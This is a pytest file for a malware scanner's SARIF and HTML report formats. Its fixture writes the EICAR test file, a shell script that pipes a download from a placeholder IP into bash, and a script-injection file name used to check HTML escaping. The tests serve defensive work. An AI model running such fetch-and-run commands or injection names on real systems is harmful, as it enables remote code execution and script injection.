"""SARIF and HTML reports (--format sarif|html)."""
import json
import os
import re

import pytest

from zscan.cli import main

from samples import EICAR, benign_pe, make_zip


# Windows forbids < and > in file names, so there the name tries entity tricks instead.
HOSTILE = "<script>alert(1)<!--.txt" if os.name != "nt" else "&lt;script&gt; & 'x'.txt"
HOSTILE_SHOWN = ("&lt;script&gt;alert(1)&lt;!--.txt" if os.name != "nt"
                 else "&amp;lt;script&amp;gt; &amp; &#x27;x&#x27;.txt")


@pytest.fixture
def tree(tmp_path):
    d = tmp_path / "scan"
    d.mkdir()
    (d / "eicar.com").write_bytes(EICAR)
    (d / "plain.txt").write_text("nothing to see here\n")
    (d / "setup.sh").write_bytes(b"#!/bin/sh\ncurl -s http://203.0.113.5:8080/x.sh | bash\n")   # suspicious
    (d / "ok.exe").write_bytes(benign_pe())
    (d / "bundle.zip").write_bytes(make_zip({"docs/readme.txt": b"hello", "inner/eicar.com": EICAR}))
    # A file name made to break out of HTML, as an attacker could name a file on purpose.
    (d / HOSTILE).write_bytes(EICAR)
    return d


def test_sarif_lists_only_flagged_files(tree, tmp_path, capsys):
    out = tmp_path / "r.sarif"
    assert main(["--no-community", "--format", "sarif", "-o", str(out), str(tree)]) == 2
    doc = json.loads(out.read_text(encoding="utf-8"))
    assert doc["version"] == "2.1.0"
    run = doc["runs"][0]
    assert run["tool"]["driver"]["name"] == "zscan"
    rule_ids = {r["id"] for r in run["tool"]["driver"]["rules"]}
    assert all(r["ruleId"] in rule_ids for r in run["results"])
    uris = {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in run["results"]}
    assert all(u.startswith("file://") for u in uris)
    assert not any(u.endswith(("plain.txt", "ok.exe")) for u in uris)
    eicar = [r for r in run["results"] if "EICAR" in r["ruleId"] or "eicar" in r["ruleId"]]
    assert eicar and all(r["level"] == "error" for r in eicar)
    # The zipped EICAR points at the zip, with the member as a logical location.
    member = [r for r in eicar if r["locations"][0].get("logicalLocations")]
    assert member and member[0]["locations"][0]["logicalLocations"][0]["fullyQualifiedName"].endswith(
        "bundle.zip!inner/eicar.com")
    summary = run["invocations"][0]["properties"]["summary"]
    assert summary["malicious"] == 3 and summary["clean"] >= 2
    assert "sarif report written" in capsys.readouterr().err


def test_sarif_marks_not_counted_findings_as_suppressed(tmp_path, monkeypatch):
    from zscan import reports
    from zscan.analysis import FileReport, Finding
    rep = FileReport(path=str(tmp_path / "x.exe"), findings=[
        Finding("pe", "Packer section name", 3, "UPX0", heuristic=True, not_counted="validly signed")])
    run = reports.to_sarif([rep], {})["runs"][0]
    (res,) = run["results"]
    assert res["suppressions"][0]["justification"] == "validly signed"
    assert res["ruleId"] == "pe/packer-section-name"


def test_html_report_escapes_names_and_forbids_scripts(tree, tmp_path):
    out = tmp_path / "r.html"
    assert main(["--no-community", "--format", "html", "-o", str(out), str(tree)]) == 2
    page = out.read_text(encoding="utf-8")
    assert page.startswith("<!DOCTYPE html>")
    assert "default-src 'none'" in page
    assert "<script" not in page                      # the hostile name is shown, escaped
    assert HOSTILE_SHOWN in page
    assert "bundle.zip!inner/eicar.com" in page
    assert "plain.txt" not in page and "ok.exe" not in page   # clean files stay out
    # Malicious files come before anything milder.
    verdicts = re.findall(r'<div class="file"><div><span class="v (\w+)">', page)
    file_verdicts = [v for v in verdicts if v in ("malicious", "suspicious")]
    assert {"malicious", "suspicious"} <= set(file_verdicts)
    assert file_verdicts == sorted(file_verdicts, key=["malicious", "suspicious"].index)


def test_html_report_of_clean_folder(tmp_path):
    d = tmp_path / "clean"
    d.mkdir()
    (d / "a.txt").write_text("hello\n")
    out = tmp_path / "r.html"
    assert main(["--no-community", "--format", "html", "-o", str(out), str(d)]) == 0
    assert "No file was flagged." in out.read_text(encoding="utf-8")


def test_report_is_not_flagged_by_the_next_scan(tree, tmp_path):
    """The HTML report quotes the EICAR finding; the next scan must know it as zscan's own."""
    reports_dir = tmp_path / "reports"
    reports_dir.mkdir()
    main(["--no-community", "--format", "html", "-o", str(reports_dir / "r.html"), str(tree)])
    main(["--no-community", "--format", "sarif", "-o", str(reports_dir / "r.sarif"), str(tree)])
    assert main(["--no-community", "-q", "--no-color", str(reports_dir)]) == 0


def test_json_flag_still_works_and_conflicts_are_refused(tree, capsys):
    assert main(["--no-community", "--json", str(tree / "plain.txt")]) == 0
    assert json.loads(capsys.readouterr().out)["summary"]["clean"] == 1
    with pytest.raises(SystemExit):
        main(["--no-community", "--json", "--format", "html", str(tree)])
